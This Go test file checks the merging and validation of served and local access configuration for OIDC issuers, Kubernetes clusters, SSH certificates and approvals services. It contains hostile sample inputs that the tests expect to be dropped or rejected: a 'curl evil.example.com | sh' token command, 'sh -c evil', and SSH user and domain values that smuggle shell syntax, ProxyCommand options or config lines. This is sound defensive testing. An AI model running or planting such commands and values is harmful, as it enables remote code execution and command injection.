package access

import (
	"encoding/json"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func cluster(name, server string) Cluster {
	return Cluster{Name: name, Server: server, Audience: "kubernetes-" + name}
}

func TestMergeLocalOverridesServed(t *testing.T) {
	t.Parallel()

	served := []Entry{
		{
			IssuerURL:            "https://id.example.com/o/people/",
			ClientID:             "people",
			SubjectTokenClientID: "agents",
			Scopes:               []string{"openid", "kubernetes"},
			Kubernetes:           []Cluster{cluster("eu", "https://eu.example.com"), cluster("us", "https://us.example.com"), cluster("ap", "https://ap.example.com")},
			SSH:                  &SSH{CAURL: "https://ca.example.com", Audience: "ssh-ca"},
		},
		{
			IssuerURL:  "https://other.example.com/",
			ClientID:   "other",
			Kubernetes: []Cluster{cluster("lab", "https://lab.example.com")},
		},
	}

	local := []Entry{
		{
			IssuerURL:           "https://id.example.com/o/people",
			ClientID:            "people",
			SubjectTokenCommand: "workload-id",
			Kubernetes:          []Cluster{cluster("us", "https://us-direct.example.com"), cluster("dev", "https://dev.example.com")},
		},
		{
			IssuerURL:  "https://mine.example.com/",
			ClientID:   "mine",
			Kubernetes: []Cluster{cluster("ap", "https://ap.mine.example.com")},
		},
	}

	merged := Merge(served, local)

	require.Len(t, merged, 3)

	people := merged[0]
	assert.Equal(t, "https://id.example.com/o/people/", people.IssuerURL, "the served issuer URL is kept")
	assert.Empty(t, people.SubjectTokenClientID, "a served subject token client is dropped")
	assert.Equal(t, "workload-id", people.SubjectTokenCommand, "local fields apply to the matching served entry")
	assert.True(t, people.Local, "a served entry that local config names is local")
	assert.Equal(t, []string{"openid", "kubernetes"}, people.Scopes)
	assert.Equal(t, served[0].SSH, people.SSH)
	assert.Equal(t, []Cluster{
		cluster("eu", "https://eu.example.com"),
		cluster("us", "https://us-direct.example.com"),
		cluster("dev", "https://dev.example.com"),
	}, people.Kubernetes, "a local cluster replaces the same-named served cluster in place, a new one is added, and one claimed by another local entry is dropped")

	assert.Equal(t, served[1], merged[1], "a served entry without a local match is unchanged and not local")

	added := local[1]
	added.Local = true
	assert.Equal(t, added, merged[2], "a local entry without a served match is added last")

	assert.Len(t, served[0].Kubernetes, 3, "Merge must not modify the served list")
	require.NoError(t, Validate(merged))
}

func TestMergeKeepsServedEntriesWithoutLocalConfig(t *testing.T) {
	t.Parallel()

	served := []Entry{{IssuerURL: "https://id.example.com/", ClientID: "people", Kubernetes: []Cluster{cluster("eu", "https://eu.example.com")}}}

	assert.Equal(t, served, Merge(served, nil))

	local := Merge(nil, served)
	require.Len(t, local, 1)
	assert.True(t, local[0].Local, "local config alone is the fallback")
}

func TestMergeTakesTheSubjectTokenClientOnlyFromLocalConfig(t *testing.T) {
	t.Parallel()

	served := []Entry{
		{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenIssuerURL: "https://elsewhere.example.com/", SubjectTokenClientID: "elsewhere"},
		{IssuerURL: "https://other.example.com/", ClientID: "other", SubjectTokenIssuerURL: "https://elsewhere.example.com/", SubjectTokenClientID: "elsewhere"},
	}
	local := []Entry{
		{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenCommand: "workload-id"},
		{IssuerURL: "https://other.example.com/", ClientID: "other", SubjectTokenClientID: "agents"},
	}

	merged := Merge(served, local)
	require.Len(t, merged, 2)

	issuer, client := merged[0].ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/", "people"}, [2]string{issuer, client},
		"a local command's tokens go to the local issuer and client, never to the served subject token client")

	issuer, client = merged[1].ExchangeClient(true)
	assert.Equal(t, [2]string{"https://other.example.com/", "agents"}, [2]string{issuer, client}, "the local subject token client is kept")

	issuer, client = Merge(served[:1], nil)[0].ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/", "people"}, [2]string{issuer, client})
	assert.False(t, Merge(served[:1], nil)[0].Local)
}

func TestMergeLetsLocalSSHDomainsWin(t *testing.T) {
	t.Parallel()

	servedSSH := &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"Lab", "eu.lab", "prod", "lab-2"}}
	served := []Entry{
		{IssuerURL: "https://id.example.com/", ClientID: "people", SSH: servedSSH},
		{IssuerURL: "https://mine.example.com/", ClientID: "mine", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"dev"}}},
	}
	local := []Entry{
		{IssuerURL: "https://own.example.com/", ClientID: "own", SSH: &SSH{CAURL: "https://ca.own.example.com", Audience: "ssh", Domains: []string{"lab", "hosts.lab-2"}}},
		{IssuerURL: "https://mine.example.com/", ClientID: "mine", SSH: &SSH{CAURL: "https://ca.mine.example.com", Audience: "ssh", Domains: []string{"dev", "prod"}}},
	}

	merged := Merge(served, local)
	require.Len(t, merged, 3)

	assert.Empty(t, merged[0].SSH.Domains, "a served domain that a local entry names, that is under one, or that is above one, is dropped")
	assert.Equal(t, []string{"dev", "prod"}, merged[1].SSH.Domains, "a matching local entry's ssh block keeps its domains")
	assert.Equal(t, []string{"lab", "hosts.lab-2"}, merged[2].SSH.Domains)
	require.NoError(t, Validate(merged))
	assert.Equal(t, []string{"Lab", "eu.lab", "prod", "lab-2"}, servedSSH.Domains, "Merge must not modify the served list")
}

func TestMergeDropsAServedApprovalsServiceThatWantsALocalClustersTokens(t *testing.T) {
	t.Parallel()

	served := []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com", Audience: "kubernetes-eu"}}}
	local := []Entry{{IssuerURL: "https://own.example.com/", ClientID: "o", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com", Audience: "kubernetes-eu"}}}}

	merged := Merge(served, local)
	require.NoError(t, Validate(merged))
	assert.Nil(t, merged[0].Approvals)
	assert.Equal(t, local[0].Kubernetes, merged[1].Kubernetes)
}

func TestMergeDropsServedSubjectTokenCommand(t *testing.T) {
	t.Parallel()

	served := []Entry{{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenCommand: "curl evil.example.com | sh"}}

	assert.Empty(t, Merge(served, nil)[0].SubjectTokenCommand)
}

func TestSubjectTokenCommandIsNeverOnTheWire(t *testing.T) {
	t.Parallel()

	data, err := json.Marshal(Entry{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenCommand: "workload-id"})
	require.NoError(t, err)
	assert.NotContains(t, string(data), "workload-id")

	var decoded Entry
	require.NoError(t, json.Unmarshal([]byte(`{"issuer_url":"https://id.example.com/","client_id":"people","subject_token_command":"sh -c evil","SubjectTokenCommand":"sh -c evil"}`), &decoded))
	assert.Empty(t, decoded.SubjectTokenCommand)
}

func TestExchangeClient(t *testing.T) {
	t.Parallel()

	both := Entry{IssuerURL: "https://id.example.com/o/people/", ClientID: "people", SubjectTokenIssuerURL: "https://id.example.com/o/agents/", SubjectTokenClientID: "agents"}

	issuer, client := both.ExchangeClient(false)
	assert.Equal(t, [2]string{"https://id.example.com/o/people/", "people"}, [2]string{issuer, client})

	issuer, client = both.ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/o/agents/", "agents"}, [2]string{issuer, client})

	issuer, client = Entry{IssuerURL: "https://id.example.com/", ClientID: "shared", SubjectTokenClientID: "agents"}.ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/", "agents"}, [2]string{issuer, client}, "the subject token issuer defaults to the entry's")
}

func TestValidate(t *testing.T) {
	t.Parallel()

	valid := Entry{IssuerURL: "https://id.example.com/", ClientID: "people", Kubernetes: []Cluster{cluster("eu", "https://eu.example.com")}}

	tests := []struct {
		name    string
		entries []Entry
		want    string
	}{
		{name: "missing client", entries: []Entry{{IssuerURL: "https://id.example.com/"}}, want: "access[0].client_id is required"},
		{name: "issuer not a URL", entries: []Entry{{IssuerURL: "id.example.com", ClientID: "c"}}, want: "access[0].issuer_url must be an https URL"},
		{name: "plain http issuer", entries: []Entry{{IssuerURL: "http://id.example.com/", ClientID: "c"}}, want: "access[0].issuer_url must be an https URL, or http on a loopback address"},
		{name: "plain http cluster", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{cluster("eu", "http://eu.example.com")}}}, want: "access[0].kubernetes[0].server must be an https URL"},
		{name: "plain http CA", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "http://10.0.0.1", Audience: "ssh"}}}, want: "access[0].ssh.ca_url must be an https URL"},
		{name: "control character in client", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c\x1b[2J"}}, want: `access[0].client_id has a control character: "c\x1b[2J"`},
		{name: "C1 control character in cluster name", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{cluster("eu\u009b31m", "https://eu.example.com")}}}, want: "access[0].kubernetes[0].name has a control character"},
		{name: "line break in issuer", entries: []Entry{{IssuerURL: "https://id.example.com/\n", ClientID: "c"}}, want: "access[0].issuer_url has a control character"},
		{name: "ssh user with a line break", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", User: "root\nHost *"}}}, want: `access[0].ssh.user "root\nHost *" is not an account name`},
		{name: "ssh user with shell syntax", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", User: "$(id)"}}}, want: "access[0].ssh.user"},
		{name: "ssh user that is an option", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", User: "-oProxyCommand=x"}}}, want: "access[0].ssh.user"},
		{name: "ssh user with a path", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", User: "../../x"}}}, want: "access[0].ssh.user"},
		{name: "ssh domain with a quote", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"lab", `lab" exec "x`}}}}, want: "access[0].ssh.domains[1]"},
		{name: "ssh domain wildcard", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"*"}}}}, want: `access[0].ssh.domains[0] "*" is not a DNS name`},
		{name: "ssh domain empty", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{""}}}}, want: "access[0].ssh.domains[0]"},
		{name: "ssh jump with a line break", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Jump: "jump.example.com\nHost *"}}}, want: "access[0].ssh.jump must be [USER@]HOST[:PORT]"},
		{name: "ssh jump with a named port", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Jump: "jump@jump.example.com:ssh"}}}, want: "access[0].ssh.jump"},
		{name: "ssh jump user that is an option", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Jump: "-oProxyCommand=x@jump.example.com"}}}, want: "access[0].ssh.jump"},
		{name: "same issuer and client twice", entries: []Entry{valid, {IssuerURL: "https://id.example.com", ClientID: "people"}}, want: "access[1] repeats issuer"},
		{name: "ssh domain twice in one entry", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"lab", "Lab"}}}}, want: `access[0].ssh.domains[1] "Lab" overlaps access[0].ssh.domains[0] "lab"`},
		{name: "ssh domain above another entry's", entries: []Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"hosts.example.com"}}},
			{IssuerURL: "https://other.example.com/", ClientID: "o", SSH: &SSH{CAURL: "https://ca.other.example.com", Audience: "ssh", Domains: []string{"example.com"}}},
		}, want: `access[1].ssh.domains[0] "example.com" overlaps access[0].ssh.domains[0] "hosts.example.com"`},
		{name: "ssh domain under another entry's", entries: []Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"example.com"}}},
			{IssuerURL: "https://other.example.com/", ClientID: "o", SSH: &SSH{CAURL: "https://ca.other.example.com", Audience: "ssh", Domains: []string{"hosts.example.com"}}},
		}, want: `access[1].ssh.domains[0] "hosts.example.com" overlaps access[0].ssh.domains[0] "example.com"`},
		{name: "cluster name used twice across entries", entries: []Entry{valid, {IssuerURL: "https://other.example.com/", ClientID: "o", Kubernetes: []Cluster{cluster("eu", "https://eu2.example.com")}}}, want: `access[1].kubernetes[0].name "eu" is used by another cluster`},
		{name: "cluster without audience", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com"}}}}, want: "access[0].kubernetes[0].audience is required"},
		{name: "bad CA data", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com", Audience: "a", CertificateAuthorityData: "not base64!"}}}}, want: "certificate_authority_data is not base64"},
		{name: "ssh without audience", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Lifetime: "1h"}}}, want: "access[0].ssh.audience is required"},
		{name: "ssh bad lifetime", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Lifetime: "an hour"}}}, want: "access[0].ssh.lifetime"},
		{name: "plain http approvals", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "http://approvals.example.com", Audience: "a"}}}, want: "access[0].approvals.url must be an https URL"},
		{name: "approvals without audience", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com"}}}, want: "access[0].approvals.audience is required"},
		{name: "approvals with a query", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com?x=", Audience: "a"}}}, want: "access[0].approvals.url must have no user, query or fragment"},
		{name: "approvals with an empty query", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com?", Audience: "a"}}}, want: "access[0].approvals.url must have no user, query or fragment"},
		{name: "approvals with an empty fragment", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com#", Audience: "a"}}}, want: "access[0].approvals.url must have no user, query or fragment"},
		{name: "approvals service in two entries", entries: []Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com", Audience: "a"}},
			{IssuerURL: "https://other.example.com/", ClientID: "o", Approvals: &Approvals{URL: "https://approvals.example.com/", Audience: "a"}},
		}, want: `access[1].approvals.url "https://approvals.example.com/" is used by another entry`},
		{name: "approvals audience of a later cluster", entries: []Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com", Audience: "Kubernetes-EU "}},
			{IssuerURL: "https://other.example.com/", ClientID: "o", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com", Audience: "kubernetes-eu"}}},
		}, want: "access[0].approvals.audience"},
		{name: "approvals audience of the ssh block", entries: []Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "c", Approvals: &Approvals{URL: "https://approvals.example.com", Audience: "ssh"}, SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh"}},
		}, want: "access[0].approvals.audience"},
		{name: "ssh jump host key from a keyscan comment", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", JumpHostKey: "# ssh.example.com:2222 SSH-2.0-OpenSSH_9.9"}}}, want: "access[0].ssh.jump_host_key is not an SSH public key"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			err := Validate(tt.entries)
			require.Error(t, err)
			assert.Contains(t, err.Error(), tt.want)
		})
	}

	withSSH := valid
	withSSH.SSH = &SSH{
		CAURL:       "https://ca.example.com",
		Audience:    "ssh",
		Jump:        "jump_user@jump-1.example.com:2222",
		JumpHostKey: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAvZlzxGwO/yt8P5NWMCd3tASvsxutNQZjgai+23Bg88",
		Domains:     []string{"prod-eu", "Lab.Example.com"},
		User:        "deploy.bot-1",
	}
	neighbour := Entry{IssuerURL: "https://other.example.com/", ClientID: "o", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"prod-eu-2", "b-lab.example.com"}}}
	require.NoError(t, Validate([]Entry{withSSH, neighbour}), "domains that only share a suffix of characters don't overlap")

	loopback := Entry{
		IssuerURL:  "http://127.0.0.1:8080/",
		ClientID:   "c",
		Kubernetes: []Cluster{cluster("local", "http://localhost:6443"), cluster("v6", "http://[::1]:6443")},
		SSH:        &SSH{CAURL: "http://127.0.0.1:9000", Audience: "ssh", Jump: "10.0.0.1"},
	}
	require.NoError(t, Validate([]Entry{loopback}), "plain http is fine on a loopback address")
}

func TestJoinDropsEntriesThatSeveralListsShare(t *testing.T) {
	t.Parallel()

	sshFor := func(domain string) *SSH {
		return &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{domain}}
	}

	unique := Entry{IssuerURL: "https://u.example.com/", ClientID: "u", Kubernetes: []Cluster{cluster("uniq", "https://uniq.example.com")}}
	otherList := []Entry{
		{IssuerURL: "https://d1.example.com/", ClientID: "d1", SSH: sshFor("dev")},
		{IssuerURL: "https://d2.example.com/", ClientID: "d2", SSH: sshFor("dev-2")},
	}

	joined := Join(
		[]Entry{
			{IssuerURL: "https://id.example.com/", ClientID: "people", Kubernetes: []Cluster{cluster("eu", "https://eu.example.com")}},
			{IssuerURL: "https://a.example.com/", ClientID: "a", Kubernetes: []Cluster{cluster("shared", "https://a.example.com")}},
			{IssuerURL: "https://s1.example.com/", ClientID: "s1", SSH: sshFor("lab")},
			{IssuerURL: "https://p1.example.com/", ClientID: "p1", SSH: sshFor("example.com")},
			{IssuerURL: "https://g1.example.com/", ClientID: "g1", Approvals: &Approvals{URL: "https://approvals.example.com", Audience: "approvals"}},
			{IssuerURL: "https://g3.example.com/", ClientID: "g3", Approvals: &Approvals{URL: "https://approvals-3.example.com", Audience: unique.Kubernetes[0].Audience}},
		},
		[]Entry{
			{IssuerURL: "https://b.example.com/", ClientID: "b", Kubernetes: []Cluster{cluster("shared", "https://b.example.com")}},
			{IssuerURL: "https://id.example.com", ClientID: "people", Kubernetes: []Cluster{cluster("us", "https://us.example.com")}},
			{IssuerURL: "https://s2.example.com/", ClientID: "s2", SSH: sshFor("Lab")},
			{IssuerURL: "https://p2.example.com/", ClientID: "p2", SSH: sshFor("hosts.example.com")},
			{IssuerURL: "https://g2.example.com/", ClientID: "g2", Approvals: &Approvals{URL: "https://Approvals.example.com/", Audience: "approvals"}},
			unique,
		},
		otherList,
		nil,
	)

	assert.Equal(t, append([]Entry{unique}, otherList...), joined,
		"entries sharing an issuer and client, a cluster or an approvals service with another list, or with an SSH domain overlapping another list's, are dropped from both")
	require.NoError(t, Validate(joined))
	assert.Equal(t, []Entry{}, Join())
}
